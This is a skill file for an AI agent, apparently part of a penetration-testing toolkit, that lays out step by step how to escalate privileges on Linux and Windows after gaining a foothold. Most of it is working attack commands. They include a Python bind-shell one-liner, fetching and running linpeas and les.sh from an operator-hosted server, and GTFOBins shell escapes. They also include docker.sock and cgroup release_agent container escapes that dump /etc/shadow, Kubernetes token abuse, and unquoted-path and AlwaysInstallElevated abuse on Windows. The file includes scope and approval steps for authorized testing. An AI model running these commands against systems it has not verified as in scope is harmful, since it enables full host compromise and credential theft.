---
name: privilege-escalation
description: >-
  Local privilege escalation (Linux/Windows): linpeas/winPEAS inventory, manual
  verification of sudo/SUID/cron/PATH/capabilities/docker vectors, container escape
  (cgroup/docker.sock/k8s SA), Windows vector set (winPEAS, unquoted paths, token
  impersonation, AlwaysInstallElevated), kernel exploit evaluation as LAST resort,
  GTFOBins matching. TRIGGER: after a foothold/shell is obtained, user says "privesc",
  "escalate", "get root", "run linpeas", or the exploitation output contains
  "next_steps: privilege-escalation". DO NOT trigger when no shell exists yet (exploitation first).
allowed-tools: linpeas pspy python3 curl bash
---
# Privilege-Escalation — Inventory, Verify, Escalate Last

Full methodology: `references/methodology.md`. Vector order is fixed by risk: sudo → SUID → cron/pspy → PATH → writable/systemd → capabilities → docker → kernel exploit (LAST, with approval).

## When to Use

- A foothold shell exists and the user asks to escalate privileges or "get root".
- The exploitation skill passed a shell and a "next_steps: privilege-escalation" pointer.

## When NOT to Use

- No shell yet — run exploitation first.
- Kernel exploit without exhausting safe vectors and without explicit approval.
- User asks for credential harvesting or pivoting after root — that is post-exploitation.

## Rationalizations to Reject

- "linpeas found nothing, root is impossible." → pspy (cron) + manual writable files + kernel candidates were not tried.
- "Kernel exploit is fastest, fire it directly." → It is the riskiest; harmless vectors come first.
- "Found SUID, I'm root." → No victory until the GTFOBins shell escape is verified.
- "I'm in the docker group, that's enough." → True, but proof required: `docker run -v /:/mnt` and show root.
- "SUID binary found, I'm root." → No finding until the escape RUNS (`<binary> -c 'sh'`); if it fails → candidate (`open`), NOT confirmed.
- "Writable file = vulnerability." → Prove the file is EXECUTED by root (cron/systemd/timer) — no execution trigger = false positive.
- "Container root = host root." → Wrong. Container `uid=0` is NOT host compromise; report container escape only with host-level proof (Step 2.5).

## Methodology

### Step 0 — Basic Information (first 10 seconds)

```bash
CASE=$(date +%Y%m%d)-<slug>          # e.g. 20260802-e01
mkdir -p work/$CASE/{evidence,scans,findings,report}
# MANDATORY output locations (fixed, do not change):
#   findings.json → work/$CASE/findings/findings.json
#   evidence files → work/$CASE/evidence/
#   scan outputs → work/$CASE/scans/
#   scope.md → work/$CASE/scope.md with:
#     target: <DOMAIN_OR_IP>
#     auth: status: granted | basis: <signed scope / bug bounty / own lab> | evidence_of_auth: <file>
#     date: YYYYMMDD
# When the run ends, also copy findings.json to the run root (benchmark archive).
```

```bash
id && whoami && hostname && uname -a && cat /etc/os-release
sudo -l 2>/dev/null
find / -perm -4000 -type f 2>/dev/null
ls -la /etc/crontab /etc/cron* /var/spool/cron 2>/dev/null
ip a && cat /etc/hosts && cat /etc/passwd | grep -v nologin
```

### Step 0.5 — Tool Check and Fallbacks (MANDATORY)

1. Check every tool you plan to use first: `command -v <tool> || echo MISSING`.
2. Missing tool → use its fallback from the common table below. Fallback also missing → do the same job with python3 stdlib (socket, urllib, http.server).
3. Note the fallback you used in findings/evidence (`tool: <fallback>`).
4. Add the missing-tool list to the report (Appendix C: tool versions — "missing: X, used: Y").

| Tool | Fallback |
|---|---|
| nc | `python3 -c 'import pty,socket,os; s=socket.socket(); s.setsockopt(socket.SOL_SOCKET,socket.SO_REUSEADDR,1); s.bind(("0.0.0.0",PORT)); s.listen(1); c,_=s.accept(); os.dup2(c.fileno(),0); os.dup2(c.fileno(),1); os.dup2(c.fileno(),2); pty.spawn("/bin/bash")'` (listener) or `bash -c 'exec 3<>/dev/tcp/0.0.0.0/PORT'` |
| nmap | python3 socket connect-scan script (port list + banner) |
| masscan | `nmap -p- -T4` (single target) |
| subfinder / dnsrecon | crt.sh curl + `dig` |
| whatweb | `curl -sI` header analysis + httpx |
| ffuf | gobuster; else `curl` loop (small wordlist) |
| nuclei | manual curl checklist (OWASP flow) |
| wafw00f | `curl -sI` + `Server:`/`X-Powered-By`/`CF-Ray` header analysis |
| sqlmap | manual python urllib payload script |
| hashcat | aircrack-ng (WPA); else python brute (small space) |
| hcxdumptool | airodump-ng handshake capture |
| crackmapexec / evil-winrm / secretsdump | impacket python suite (`GetUserSPNs.py`, `secretsdump.py`, `wmiexec.py`) |
| chisel / ligolo | `ssh -D 1080` SOCKS5 |
| pandoc | report.md standalone deliverable (PDF optional) |
| sherlock | manual site-check list or python requests |
| whois | RDAP: `curl -s https://rdap.org/domain/example.com` |

A missing tool NEVER stops the skill — warn, use the fallback, continue.

### Step 1 — Automated Inventory (linpeas)

```bash
python3 -m http.server 8000    # own machine
wget -q http://<YOUR_IP>:8000/linpeas.sh -O /tmp/linpeas.sh && chmod +x /tmp/linpeas.sh
./linpeas.sh > /tmp/linpeas.out 2>&1
grep -iE "possible|vulnerable|writable|interesting|CVE-" /tmp/linpeas.out | head -50
```

- linpeas produces CANDIDATES, not findings. Every candidate is manually verified.

### Step 2 — Vector Verification (safest first)

```bash
sudo -l    # "(ALL) NOPASSWD: /usr/bin/vim" → sudo vim -c ':!sh' (GTFOBins)
find / -perm -4000 -type f 2>/dev/null   # SUID → GTFOBins escape, e.g. python3 setuid
cat /etc/crontab && ls -la /etc/cron.d/  # writable root-run script → inject payload
pspy64 -i 1 -c 2 2>/dev/null             # invisible crons — wait 60-120s
find / -writable -type f 2>/dev/null | grep -vE "^/(proc|sys|run)"
getcap -r / 2>/dev/null                  # cap_setuid+ep on a binary → setuid exploit
id | grep -E "docker|lxd"                # docker group → docker run -v /:/mnt
```

- PATH hijack only when the cron/script uses a relative path (`cat /etc/crontab` first).
- SUID shells: `bash -p`, never plain `bash` (euid drops).

```bash
# Extra vectors (beyond the 7 above):
# NFS: showmount -e localhost → no_root_squash mount → host root via suid binary
# LD_PRELOAD (if sudo -l shows env_keep=LD_PRELOAD): check the sudo -l output
# systemd timers: systemctl list-timers --all            # schedulers outside cron
# tmux/screen: tmux ls; tmux attach -t <sess>            # root tmux socket world-readable?
# screen -ls
# doas: cat /etc/doas.conf                               # systems using doas instead of sudo
# /etc/passwd: test -w /etc/passwd → add hash (openssl passwd) — adding a user needs approval, NOT destructive
# SSH keys: find / -name "id_rsa" -o -name "*.pem" 2>/dev/null | grep -v proc   # root key world-readable
```

GTFOBins rule — for every sudo/SUID finding:
```bash
curl -s "https://gtfobins.github.io/gtfobins/<binary>/" | grep -iE "sudo|suid" | head -20
# offline: /usr/share/gtfobins/ if present, else grep -r "<binary>" /usr/share/gtfobins/ 2>/dev/null
# no match → try manually: <binary> -c 'sh' (python), vim -c ':!sh', find . -exec sh -p \;
# Rule: the working escape goes into root-proof.txt + "GTFOBins: <binary>" in references.
```

Trigger-proof rule — every vector candidate needs execution evidence:
- cron candidate → the cron line + the script actually ran (timestamp change / output file).
- SUID candidate → the escape command output (`uid=0`).
- No trigger evidence → candidate (`open`), not confirmed.

False Positive Discipline (decoy vectors — web-app Step 4.5 pattern, applied locally):
- Static-string check: a "SUID" binary that prints a fake root banner on EVERY input (identical output) is a decoy — diff the outputs across arguments.
- Latency-consistency check: a real escape executes commands (output/time varies); 3 runs with identical output and constant latency → no code path.
- Banner-only check: `strings <binary> | grep "uid=0"` shows the banner baked in → canned output; run the actual GTFOBins escape and confirm `id` CHANGES.
- Decoy confirmed → `status: "false-positive"` + Unscored + evidence (3-test output). Never list a decoy as confirmed root.

### Step 2.5 — Container Escape

Detect the container first, then escape only with host-level proof:
```bash
ls /.dockerenv 2>/dev/null; cat /proc/1/cgroup 2>/dev/null | grep -iE "docker|kubepods|lxc"; capsh --print 2>/dev/null | head -5
```

1. docker.sock access (writable socket on host or mounted into the container):
   ```bash
   curl -s --unix-socket /var/run/docker.sock http://localhost/containers/json   # list containers
   # escape to host root — privileged container mounting /:
   curl -s --unix-socket /var/run/docker.sock -H "Content-Type: application/json" \
     -d '{"Image":"alpine","Cmd":["/bin/sh","-c","id > /host/tmp/pwn.txt"],"Binds":["/:/host"],"Privileged":true}' \
     http://localhost/containers/create?name=pwn
   curl -s --unix-socket /var/run/docker.sock -X POST http://localhost/containers/pwn/start
   # docker CLI present → docker run -v /:/mnt --privileged -it alpine chroot /mnt sh
   ```
2. Privileged container (cap_sys_admin + device cgroup — release_agent escape):
   ```bash
   mkdir /tmp/cgrp && mount -t cgroup -o rdma cgroup /tmp/cgrp && mkdir /tmp/cgrp/x
   echo 1 > /tmp/cgrp/x/notify_on_release
   host_path=$(sed -n 's/.*\perdir=\([^,]*\).*/\1/p' /etc/mtab)
   echo "$host_path/cmd" > /tmp/cgrp/release_agent
   # /cmd: #!/bin/sh  cat /etc/shadow > $host_path/shadow.txt
   sh -c "echo \$\$ > /tmp/cgrp/x/cgroup.procs"   # trigger → release_agent runs on the host
   ```
3. nsenter (host PID namespace visible): `nsenter --target 1 --mount --uts --ipc --net --pid -- sh` → host namespaces.
4. k8s service account (inside a pod):
   ```bash
   cat /var/run/secrets/kubernetes.io/serviceaccount/token 2>/dev/null
   curl -k -H "Authorization: Bearer $(cat .../token)" https://kubernetes.default.svc/api/v1/namespaces/default/pods
   # weak RBAC → create a pod with a hostPath mount → host file access
   ```
5. Known escapes to consider (version-dependent, exploitation-skill rules apply): CVE-2019-5736 (runC), CVE-2022-0492 (cgroup), CVE-2021-22555 (netfilter), CVE-2020-14386 (af_packet).

Rule — container root ≠ host root: `id` = uid=0 inside a container is NOT host compromise. Report "container escape" (CWE-250/CWE-653) only with host-level proof (host file read/write, host PID 1 visible, host `/etc/shadow`). Without proof → candidate (`open`), Unscored.

### Step 2.6 — Windows Vector Set (Windows target)

OS check first: `systeminfo` / `whoami /priv` — Linux commands fail on Windows.

1. Inventory: `whoami /priv && whoami /groups; systeminfo; net user; sc query state= all`
2. winPEAS present → run it; missing → manual set:
   a. Unquoted service path: `wmic service get name,pathname | findstr /v "\""` → space in path + no quotes → hijack the writable dir/binary
   b. Weak service permissions: `sc qc <svc>` (BINARY_PATH_NAME) → `icacls` the binary — writable → replace it
   c. AlwaysInstallElevated: `reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated` → 1 → `msiexec /i evil.msi` (SYSTEM)
   d. Token impersonation: `SeImpersonatePrivilege` / `SeAssignPrimaryTokenPrivilege` → potato family (JuicyPotato/PrintSpoofer) — read-only environments: detect + report only
   e. UAC: `EnableLUA=0` → high-integrity token directly; otherwise detect + report, do not write a bypass
3. Proof: `whoami` showing `NT AUTHORITY\SYSTEM` + flag/password file read → root-proof.txt pattern (Step 4).

### Step 3 — Kernel Exploit (LAST RESORT, with approval)

```bash
wget -q http://<YOUR_IP>:8000/les.sh -O /tmp/les.sh && bash /tmp/les.sh | grep -iE "CVE-2[0-9]{3}" | head -10
uname -a   # match kernel version against the exploit's supported range
```

- Kernel exploit = crash risk (foothold loss, client outage). Lab/client approval required before running.

### Step 4 — Proof and Normalize

```bash
id > work/$(date +%Y%m%d)-case/evidence/root-proof.txt
cat /etc/shadow | head -3 >> work/$(date +%Y%m%d)-case/evidence/root-proof.txt
sha256sum work/$(date +%Y%m%d)-case/evidence/root-proof.txt
python3 skills/privilege-escalation/scripts/normalize_privilege_escalation.py /tmp/linpeas.out \
  --target <HOST> > work/$(date +%Y%m%d)-case/findings.json
```

- Mandatory proof: `id` showing `uid=0`, `whoami`, `/etc/shadow` access.
- The normalize script parses linpeas output for SUID, capabilities, sudo NOPASSWD, writable files, and kernel CVE indicators.

## Output Schema

CONTRACT (mandatory): findings.json is a BARE JSON ARRAY at the root — never wrap it in an object like {"findings": [...]}.
Wrong: {"findings": [{...}]}   → validator rejects (exit 1)
Right: [{...}, {...}]          → validator accepts
Each finding is ONE finding object from schemas/findings.schema.json.

Severity rules:
- "Unscored" → vector "" (EMPTY) + baseScore 0.0. Filled vector + Unscored = validator error.
- Scored finding → vector "CVSS:4.0/..." + baseScore + severity band (Low/Medium/High/Critical).
- Unscored when: asset inventory (open port, subdomain, banner), decoy/false-positive, impact not yet determined.

Scoring contract:
1. If the impact is clear at discovery (e.g. verified SQLi → auth bypass): score immediately with CVSS 4.0 (vector + baseScore + severity).
2. If the impact is unclear or it is asset inventory (open port, subdomain, banner, decoy): Unscored (empty vector + 0.0).
3. The reporting skill scores the remaining Unscored findings at merge; already scored findings are left untouched (highest severity kept).
4. Either way the validator rule holds: Unscored = empty vector + 0.0.

After writing, MANDATORY: python3 skills/reporting/scripts/validate_findings.py work/$CASE/findings/findings.json (exit 0 required).


Every finding follows `schemas/findings.schema.json` (draft-07). Key fields:

```json
{
  "id": "PRIV-001",
  "skill": "privilege-escalation",
  "target": "target",
  "title": "Sudo NOPASSWD: /usr/bin/vim",
  "description": "linpeas + sudo -l: user www-data may run /usr/bin/vim as root without a password. GTFOBins: vim escape → root shell.",
  "severity": {"cvss40": {"vector": "", "baseScore": 0.0, "severity": "Unscored"}},
  "evidence": [{"file": "linpeas.out", "hash": "<sha256>", "note": "privesc indicator in linpeas output"}],
  "remediation": "Remove the NOPASSWD entry and drop vim from sudoers; apply least privilege.",
  "references": ["GTFOBins: vim"],
  "detected_at": "2026-08-02T10:00:00+00:00",
  "status": "confirmed"
}
```

- Findings stay `Unscored` unless the impact is verified (root obtained, proof exists) — see the scoring contract above.

## Pitfalls

- Kernel exploit first → system crash, foothold loss, client outage. Safe vectors first, kernel LAST.
- Treating all of linpeas output as findings → 1000 lines of junk report. Filter + manual verification.
- Skipping GTFOBins → "found SUID vim but no shell". Every sudo/SUID binary needs its GTFOBins match.
- PATH hijack without checking absolute paths → wasted vector. `cat /etc/crontab` first.
- Plain `bash` on SUID shells → euid drops, no root. `bash -p`.
- Linux tools on Windows → "command not found". OS detection first: `systeminfo` / `whoami /priv`.
- Killing pspy too early → the cron escapes. Watch 60–120 s minimum.
- Root claim without proof → report rejected. `id` (uid=0) to file, mandatory.
- Reporting container root as host root → wrong impact, rejected finding. Container root ≠ host root (Step 2.5).
- Running Linux-only checks on a Windows target → "command not found". OS detection first, then Step 2.6.
- Trusting a decoy SUID banner ("uid=0") without running the escape → false positive. Run the escape, confirm `id` changes.

## Verification
- MANDATORY: `python3 skills/reporting/scripts/validate_findings.py work/$CASE/findings/findings.json` → exit 0. Without exit 0 the task is NOT complete.

- `findings.json` validates: `python3 skills/reporting/scripts/validate_findings.py work/<case>/findings.json` → exit 0.
- Every candidate was manually verified (GTFOBins match / proof command), not just listed.
- `root-proof.txt` (or equivalent) exists with `uid=0` output and is hashed.
- Vector order followed: kernel exploit only after safe vectors exhausted + approval.
- Container escape reported only with host-level proof; container root ≠ host root (Step 2.5).
- Windows vectors verified with winPEAS/manual proof (`NT AUTHORITY\SYSTEM` output in evidence) (Step 2.6).
- Decoy vectors marked `status: "false-positive"` + Unscored + 3-test evidence.
